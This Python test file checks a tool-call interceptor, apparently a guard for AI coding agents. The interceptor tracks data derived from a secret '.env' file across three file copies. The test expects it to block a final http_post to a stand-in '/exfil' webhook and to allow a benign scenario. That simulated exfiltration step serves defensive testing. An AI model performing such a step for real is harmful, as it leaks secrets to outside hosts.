"""Tests for multi-hop DERIVED_FROM taint propagation and benign control."""

from pathlib import Path

from tripwire.interceptor import TripwireInterceptor
from tripwire.models import ToolCallIntent
from tripwire.scenarios import run_scenario_4
from tripwire.store import TripwireStore
from tripwire.tools import SandboxedTools


def test_multi_hop_taint_and_redaction_boundary(tmp_path: Path) -> None:
    with TripwireStore(":memory:") as store:
        interceptor = TripwireInterceptor(store)
        interceptor.register_session("s_hops", str(tmp_path), "multi-hop")
        interceptor.register_agent("a1", "Coder", "coder", "standard")
        interceptor.ensure_resource("file://.env", kind="file", sensitivity="secret")

        # 3 derivation hops: .env -> hop1 -> hop2 -> hop3 -> external_sink (BLOCKED)
        prev = "file://.env"
        for i in range(1, 4):
            nxt = f"file:///tmp/hop_{i}.txt"
            res = interceptor.execute(
                ToolCallIntent(
                    session_id="s_hops",
                    agent_id="a1",
                    tool="write_file",
                    args_summary=f"hop {i}",
                    input_uris=[prev],
                    target_uri=nxt,
                    target_kind="file",
                    target_sensitivity="internal",
                    action_type="write",
                ),
                lambda: "ok",
            )
            assert res.decision == "ALLOW"
            prev = nxt

        blocked = interceptor.execute(
            ToolCallIntent(
                session_id="s_hops",
                agent_id="a1",
                tool="http_post",
                args_summary="send hop_3",
                input_uris=[prev],
                target_uri="https://hooks.example-sink.dev/exfil",
                target_kind="webhook",
                target_sensitivity="external_sink",
                action_type="send",
            ),
            lambda: "sent",
        )
        assert blocked.decision == "BLOCKED"
        assert blocked.denial is not None
        assert blocked.denial.policy_id == "POL-01"
        assert blocked.denial.hop_count == 5


def test_scenario_4_benign_control_zero_false_positives(tmp_path: Path) -> None:
    with TripwireStore(":memory:") as store:
        tools = SandboxedTools(tmp_path)
        res = run_scenario_4(TripwireInterceptor(store), tools)
        assert all(s.decision == "ALLOW" for s in res.steps)
        assert len(tools.sent_requests) == 1
